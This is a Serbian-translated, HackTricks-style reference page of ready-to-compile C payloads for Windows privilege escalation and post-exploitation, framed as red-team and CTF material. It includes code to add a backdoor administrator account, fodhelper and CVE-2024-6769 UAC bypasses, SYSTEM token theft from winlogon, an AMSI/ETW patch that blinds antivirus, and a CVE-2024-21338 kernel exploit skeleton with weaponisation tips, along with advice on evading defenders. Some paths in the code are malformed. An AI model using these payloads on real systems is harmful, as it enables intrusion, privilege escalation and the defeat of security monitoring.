# <span class="translation-source-anchor" id="windows-c-payloads"></span>C payload-i za Windows

{{#include ../../banners/hacktricks-training.md}}

Ova stranica prikuplja **kratke, samostalne C isečke koda** koji su korisni tokom lokalne eskalacije privilegija u Windowsu ili nakon eksploatacije.  Svaki payload je osmišljen tako da se **lako kopira i nalepi**, zahteva samo Windows API / C runtime i može da se prevede pomoću `i686-w64-mingw32-gcc` (x86) ili `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Ovi payload-i pretpostavljaju da proces već ima minimalne privilegije potrebne za obavljanje radnje (npr. `SeDebugPrivilege`, `SeImpersonatePrivilege` ili kontekst srednjeg nivoa integriteta za zaobilaženje UAC-a).  Namenjeni su za **red-team ili CTF okruženja** u kojima je eksploatacija ranjivosti omogućila izvršavanje proizvoljnog nativnog koda.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Dodavanje lokalnog administratorskog korisnika

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Zaobilaženje UAC-a – otmica registra za `fodhelper.exe` (srednji → visoki nivo integriteta)
Kada se pokrene pouzdani binarni fajl **`fodhelper.exe`** , on upituje navedenu putanju registra **bez filtriranja glagola `DelegateExecute`**.  Postavljanjem naše komande pod taj ključ napadač može da zaobiđe UAC *bez* zapisivanja fajla na disk.<sup>[[1]](#references)</sup>

*Putanja registra koju upituje `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Minimalni PoC koji otvara povišeni `cmd.exe`:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Testirano na Windows 10 22H2 i Windows 11 23H2 (zakrpe iz jula 2025). Zaobilaženje i dalje funkcioniše jer Microsoft nije ispravio nedostajuću proveru integriteta u putanji `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Zaobilaženje UAC-a – trovanje keša konteksta aktivacije (`ctfmon.exe`, CVE-2024-6769)
Preusmeravanje diska i trovanje keša konteksta aktivacije i dalje funkcionišu na zakrpljenim verzijama Windowsa 10/11 jer `ctfmon.exe` radi kao pouzdani UI proces visokog nivoa integriteta koji bez problema učitava sa imitiranog `C:` diska pozivaoca i ponovo koristi sva preusmeravanja DLL-ova koja je `CSRSS` keširao. Zloupotreba se odvija ovako: preusmerite `C:` na skladište pod kontrolom napadača, postavite trojanizovani `msctf.dll`, pokrenite `ctfmon.exe` da biste dobili visok nivo integriteta, a zatim zatražite od `CSRSS` da kešira manifest koji preusmerava DLL koji koristi automatski povišeni binarni fajl (npr. `fodhelper.exe`) kako bi sledeće pokretanje preuzelo vaš payload bez UAC upita.<sup>[[5]](#references)</sup>

Практични ток рада:
1. Pripremite lažno stablo `%SystemRoot%\System32` i kopirajte legitimni binarni fajl koji planirate da otmete (često `ctfmon.exe`).
2. Upotrebite `DefineDosDevice(DDD_RAW_TARGET_PATH)` da biste preusmerili `C:` u svom procesu; zadržite `DDD_NO_BROADCAST_SYSTEM` kako bi promena ostala lokalna.
3. Postavite DLL i manifest u lažno stablo, pozovite `CreateActCtx/ActivateActCtx` da biste ubacili manifest u keš konteksta aktivacije, a zatim pokrenite automatski povišeni binarni fajl kako bi preusmerio DLL direktno na vaš shellcode.
4. Kada završite, izbrišite stavku iz keša (`sxstrace ClearCache`) ili ponovo pokrenite računar da biste uklonili tragove napadača.

<details>
<summary>C — Pomoćna funkcija za lažni disk i trovanje manifestom (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Savet za čišćenje: nakon što dobijete SYSTEM, tokom testiranja pozovite `sxstrace Trace -logfile %TEMP%\sxstrace.etl`, a zatim `sxstrace Parse` — ako u evidenciji vidite naziv svog manifesta, mogu ga videti i branioci, zato menjajte putanje pri svakom pokretanju.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Pokrenite SYSTEM ljusku dupliranjem tokena (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Ako trenutni proces ima **obe** privilegije `SeDebug` i `SeImpersonate` (što je uobičajeno za mnoge servisne naloge), možete ukrasti token iz procesa `winlogon.exe`, duplirati ga i pokrenuti proces sa povišenim privilegijama:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Za detaljnije objašnjenje načina rada pogledajte:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>AMSI i ETW zakrpa u memoriji (izbegavanje odbrane)
Većina modernih AV/EDR mehanizama oslanja se na **AMSI** i **ETW** za pregled zlonamernog ponašanja.  Rano zakrpljivanje oba interfejsa unutar trenutnog procesa sprečava skeniranje skriptnih sadržaja (npr. PowerShell, JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Gornja zakrpa važi samo za trenutni proces; pokretanje novog PowerShell-a nakon njene primene omogućiće izvršavanje bez AMSI/ETW nadzora.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Kreirajte podređeni proces kao Protected Process Light (PPL)
Zatražite nivo PPL zaštite za podređeni proces u trenutku kreiranja pomoću `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Ovo je dokumentovani API i uspeće samo ako je ciljna slika potpisana za traženu klasu potpisnika (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Najčešće korišćeni nivoi:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Proverite rezultat pomoću programa Process Explorer/Process Hacker tako što ćete pregledati kolonu Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Od Local Service do jezgra preko Smart-Hash-a u `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` izlaže objekt uređaja (`\\.\\AppID`) čiji IOCTL za održavanje Smart-Hash-a prihvata pokazivače na funkcije koje dostavi korisnik kad god pozivalac radi kao `LOCAL SERVICE`; Lazarus to zloupotrebljava da bi onemogućio PPL i učitao proizvoljne upravljačke programe, zato bi crveni timovi trebalo da imaju unapred pripremljen okidač za upotrebu u laboratoriji.<sup>[[6]](#references)</sup>

Napomene za rad:
- I dalje vam je potreban token `LOCAL SERVICE`. Ukradite ga iz procesa `Schedule` ili `WdiServiceHost` pomoću privilegije `SeImpersonatePrivilege`, a zatim se lažno predstavljajte kao taj nalog pre pristupa uređaju kako bi ACL provere prošle.
- IOCTL `0x22A018` očekuje strukturu koja sadrži dva pokazivača na povratne funkcije (dužina upita + funkcija čitanja). Usmerite oba na korisničke pomoćne funkcije koje izrađuju prepis tokena ili mapiraju primitive za ring-0, ali ostavite baferе kao RWX kako se KernelPatchGuard ne bi srušio usred lanca.
- Nakon uspeha, prekinite lažno predstavljanje i zatvorite rukovalac uređaja; branioci sada traže neočekivane rukovaoce za `Device\\AppID`, zato ga zatvorite odmah nakon sticanja privilegija.

<details>
<summary>C - Osnovni kostur okidača za zloupotrebu Smart-Hash-a u `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Minimalna dorada za naoružanu verziju: mapirajte RWX odeljak pomoću `VirtualAlloc`, kopirajte u njega pomoćnu funkciju za dupliranje tokena, postavite `KernelThunk = section` i, kada se `DeviceIoControl` vrati, trebalo bi da imate SYSTEM privilegije čak i pod PPL-om.

---

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Prvi unos: Dobrodošlica i bezdatotečno zaobilaženje UAC-a (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Zaobilaženje AMSI-ja zakrpom memorije](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – minimalni pokretač PPL procesa](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Funkcija UpdateProcThreadAttribute (Win32 aplikacije) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Нови ланац експлоатације омогућава заобилажење Windows UAC-а](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus и FudModule руткит: више од BYOVD-а, уз zero-day рањивост од администратора до језгра](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
